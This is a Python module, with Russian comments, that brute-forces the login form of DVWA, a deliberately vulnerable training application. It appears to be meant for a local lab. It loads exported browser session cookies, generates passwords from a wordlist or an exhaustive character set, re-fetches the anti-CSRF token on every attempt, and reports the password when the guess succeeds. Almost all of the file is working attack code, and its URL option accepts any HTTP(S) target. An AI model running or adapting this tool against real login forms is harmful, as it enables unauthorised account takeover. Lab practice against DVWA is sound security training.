"""Перебор учебной HTTP-формы DVWA, независимо от офлайн-проверки хэшей."""

import argparse
import http.cookiejar
import json
import math
import signal
import sys
import urllib.error
import urllib.parse
import urllib.request
from html.parser import HTMLParser
from itertools import product
from threading import Event
from time import perf_counter

from .candidates import read_batches, resolve_charset


class FormParser(HTMLParser):
    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.fields = {}
        self.text = []

    def handle_starttag(self, tag, attrs):
        attrs = dict(attrs)
        if tag == "input" and attrs.get("name"):
            self.fields[attrs["name"]] = attrs.get("value", "")

    def handle_data(self, data):
        self.text.append(data)


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


class HTTPStatusError(ValueError):
    """Запрос завершён HTTP-ответом, который останавливает перебор."""


class Client:
    def __init__(self, url, cookies=None, timeout=10):
        parts = urllib.parse.urlsplit(url)
        if (parts.scheme not in ("http", "https") or not parts.hostname
                or parts.username or parts.password or parts.query or parts.fragment):
            raise ValueError("URL должен быть HTTP(S)-адресом формы без параметров и учётных данных")
        self.url = url
        self.timeout = timeout
        jar = http.cookiejar.MozillaCookieJar(cookies)
        if cookies:
            jar.load(ignore_discard=True, ignore_expires=True)
            for cookie in list(jar):
                # В экспортах Netscape срок 0 обозначает сессионную cookie.
                # http.cookiejar иначе воспринимает его как 01.01.1970.
                if cookie.expires == 0:
                    cookie.expires = None
                    cookie.discard = True
                elif cookie.is_expired():
                    jar.clear(cookie.domain, cookie.path, cookie.name)
            if not any(jar):
                raise ValueError("В cookie-файле нет действующих cookie; заново войдите в DVWA и экспортируйте сессию")
        self.opener = urllib.request.build_opener(
            urllib.request.ProxyHandler({}), NoRedirect(),
            urllib.request.HTTPCookieProcessor(jar))

    def get(self, params=None):
        url = self.url
        if params is not None:
            url += "?" + urllib.parse.urlencode(params, errors="surrogateescape")
        try:
            response = self.opener.open(url, timeout=self.timeout)
        except urllib.error.HTTPError as exc:
            response = exc
        except (urllib.error.URLError, TimeoutError, OSError) as exc:
            raise ValueError(f"Сбой HTTP-запроса ({type(exc).__name__}); перебор остановлен") from exc
        with response:
            status = response.code
            if status == 429:
                raise HTTPStatusError("HTTP 429: блокировка или лимит попыток; Retry-After="
                                 + response.headers.get("Retry-After", "не указан"))
            if status not in (200, 401):
                raise HTTPStatusError(f"HTTP {status}: проверьте сессию и адрес формы")
            body = response.read(2 * 1024 * 1024 + 1)
            if len(body) > 2 * 1024 * 1024:
                raise ValueError("Ответ превышает 2 МиБ")
            encoding = response.headers.get_content_charset() or "utf-8"
        page = FormParser()
        page.feed(body.decode(encoding, errors="replace"))
        page.close()
        return status, page

    def token(self):
        status, page = self.get()
        if status != 200 or not {"username", "password"} <= page.fields.keys():
            raise ValueError("Не найдена форма перебора; проверьте cookie DVWA")
        return page.fields.get("user_token")

    def attempt(self, username, password, token):
        params = dict(username=username, password=password, Login="Login")
        if token is not None:
            params["user_token"] = token
        status, page = self.get(params)
        text = " ".join(page.text)
        if status == 200 and "Welcome to the password protected area" in text:
            return True
        if "Username and/or password incorrect." in text:
            return False
        raise ValueError("Неизвестный ответ формы: перебор остановлен")


def candidates(args, stop):
    if args.wordlist:
        for batch in read_batches(args.wordlist, stop):
            yield from batch
    else:
        for length in range(args.min_len, args.max_len + 1):
            for chars in product(args.charset, repeat=length):
                if stop.is_set():
                    return
                yield "".join(chars)


def main(argv=None):
    cli = argparse.ArgumentParser(description="Перебор формы локального учебного стенда DVWA")
    cli.add_argument("--url", default="http://127.0.0.1:4280/vulnerabilities/brute/")
    cli.add_argument("--username", default="admin")
    cli.add_argument("--cookies", help="экспорт cookie браузера в формате Netscape")
    cli.add_argument("--wordlist", help="словарь вместо полного перебора")
    cli.add_argument("--charset", default="digits")
    cli.add_argument("--min-len", type=int, default=1)
    cli.add_argument("--max-len", type=int, default=4)
    cli.add_argument("--delay", type=float, default=0.1, help="пауза между попытками, секунды")
    cli.add_argument("--timeout", type=float, default=10)
    args = cli.parse_args(argv)
    args.charset = "".join(dict.fromkeys(resolve_charset(args.charset)))
    if not args.charset or not 1 <= args.min_len <= args.max_len <= 64:
        cli.error("нужен непустой алфавит и 1 <= min-len <= max-len <= 64")
    if not math.isfinite(args.delay) or args.delay < 0 or not math.isfinite(args.timeout) or args.timeout <= 0:
        cli.error("delay должен быть конечным >= 0, timeout — конечным > 0")
    stop = Event()
    previous = {}
    attempts = 0
    start = perf_counter()
    try:
        client = Client(args.url, args.cookies, args.timeout)
        for sig in (signal.SIGINT, signal.SIGTERM):
            previous[sig] = signal.signal(sig, lambda *_: stop.set())
        token = client.token()
        for password in candidates(args, stop):
            if stop.is_set():
                break
            try:
                found = client.attempt(args.username, password, token)
            except HTTPStatusError:
                # Ответ с блокировкой тоже завершает отправленную попытку.
                attempts += 1
                raise
            attempts += 1
            if found:
                print("НАЙДЕН пароль: " + json.dumps(password, ensure_ascii=True))
                return 0
            if stop.wait(args.delay):
                break
            if token is not None:
                token = client.token()
        print("cancelled" if stop.is_set() else "exhausted: пароль не найден")
        return 130 if stop.is_set() else 0
    except (ValueError, OSError, urllib.error.URLError) as exc:
        print(f"ошибка: {exc}", file=sys.stderr)
        return 2
    finally:
        for sig, old in previous.items():
            signal.signal(sig, old)
        duration = perf_counter() - start
        print(f"попыток: {attempts} | время: {duration:.3f}s | "
              f"скорость: {attempts / duration if duration else 0:.1f} попыток/сек")
